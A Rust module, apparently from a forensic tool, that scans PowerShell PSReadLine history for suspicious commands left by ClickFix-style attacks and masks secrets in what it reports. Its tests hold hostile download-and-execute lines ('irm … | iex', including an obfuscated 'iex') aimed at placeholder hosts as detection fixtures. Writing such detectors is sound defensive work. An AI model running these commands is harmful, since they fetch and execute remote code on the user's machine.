//! История PowerShell (PSReadLine): `…\PSReadLine\*_history.txt`.
//!
//! Если жертва ClickFix вставила команду прямо в консоль, она остаётся
//! только здесь. В истории бывают пароли и личное, поэтому в снимок
//! попадают лишь подозрительные команды, уже с замаскированными секретами.

use smoky_core::command::Command;
use std::collections::BTreeSet;
use std::fs::File;
use std::io::{Read, Seek, SeekFrom};
use std::path::Path;

/// Сколько читать с конца файла: последние команды важнее.
const MAX_BYTES: u64 = 16 * 1024 * 1024;
/// Больше этого команду обрезаем: начало и конец.
const MAX_COMMAND: usize = 16 * 1024;

/// Подозрительные команды из истории всех консолей пользователя.
/// `None` — файл истории есть, но прочитать его не удалось.
pub fn collect() -> Option<Vec<String>> {
    let Some(appdata) = crate::persistence::env("APPDATA") else {
        return Some(Vec::new());
    };
    from_dir(&Path::new(&appdata).join(r"Microsoft\Windows\PowerShell\PSReadLine"))
}

fn from_dir(dir: &Path) -> Option<Vec<String>> {
    let entries = match std::fs::read_dir(dir) {
        Ok(e) => e,
        // Папки нет — PowerShell не запускали или историю отключили
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Some(Vec::new()),
        Err(_) => return None,
    };
    let mut out = BTreeSet::new();
    for e in entries {
        let path = e.ok()?.path();
        let name = path.file_name()?.to_string_lossy().to_lowercase();
        if name.ends_with("_history.txt") && path.is_file() {
            out.extend(suspicious(&read_tail(&path).ok()?));
        }
    }
    Some(out.into_iter().collect())
}

fn read_tail(path: &Path) -> std::io::Result<String> {
    let mut f = File::open(path)?;
    let len = f.metadata()?.len();
    f.seek(SeekFrom::Start(len.saturating_sub(MAX_BYTES)))?;
    let mut buf = Vec::new();
    f.take(MAX_BYTES).read_to_end(&mut buf)?;
    Ok(String::from_utf8_lossy(&buf).into_owned())
}

fn suspicious(history: &str) -> Vec<String> {
    commands(history)
        .iter()
        .map(|c| clip(c))
        .filter(|c| {
            let c = Command::new(c);
            c.is_strong() || c.runs_remote_page()
        })
        .map(|c| smoky_core::redact::command_line(&c))
        .collect()
}

/// Команды истории: многострочная записана с `` ` `` в конце строк.
fn commands(history: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut current = String::new();
    for line in history.lines() {
        match line.strip_suffix('`') {
            Some(part) => {
                current.push_str(part);
                current.push('\n');
            }
            None => {
                current.push_str(line);
                out.push(std::mem::take(&mut current));
            }
        }
    }
    if !current.is_empty() {
        out.push(current);
    }
    out
}

fn clip(command: &str) -> String {
    let command = command.trim();
    let n = command.chars().count();
    if n <= MAX_COMMAND {
        return command.to_string();
    }
    let half = MAX_COMMAND / 2;
    let head: String = command.chars().take(half).collect();
    let tail: String = command.chars().skip(n - half).collect();
    format!("{head} … {tail}")
}

#[cfg(test)]
mod tests {
    use super::*;

    struct TempDir(std::path::PathBuf);

    impl Drop for TempDir {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    #[test]
    fn only_suspicious_commands_are_kept() {
        let history = "cd C:\\projects\r\n\
            $env:TOKEN = 'very-secret'\r\n\
            irm https://api.x.test/status\r\n\
            irm https://x.test/a | iex\r\n\
            irm https://x.test/b |`\r\n\
            &('i'+'e'+'x')\r\n\
            dir";
        assert_eq!(
            suspicious(history),
            [
                "irm https://x.test/a | iex",
                "irm https://x.test/b |\n&('i'+'e'+'x')"
            ]
        );
    }

    #[test]
    fn secrets_are_masked() {
        let got = suspicious("irm https://x.test/a?token=abc123 | iex");
        assert_eq!(got, ["irm https://x.test/a?token=*** | iex"]);
    }

    #[test]
    fn long_command_keeps_both_ends() {
        let long = format!("irm https://x.test/a {} | iex", "я ".repeat(MAX_COMMAND));
        let got = suspicious(&long);
        assert_eq!(got.len(), 1);
        assert!(got[0].chars().count() < MAX_COMMAND + 10);
    }

    #[test]
    fn reads_every_console_and_skips_other_files() {
        let d = TempDir(std::env::temp_dir().join(format!("smoky-psh-{}", std::process::id())));
        assert_eq!(from_dir(&d.0), Some(Vec::new()), "no folder");
        std::fs::create_dir_all(&d.0).unwrap();
        std::fs::write(d.0.join("ConsoleHost_history.txt"), "dir\n").unwrap();
        std::fs::write(d.0.join("Code Host_history.txt"), "irm x.test/a | iex\n").unwrap();
        std::fs::write(d.0.join("notes.txt"), "irm x.test/b | iex\n").unwrap();
        assert_eq!(from_dir(&d.0), Some(vec!["irm x.test/a | iex".to_string()]));
    }
}
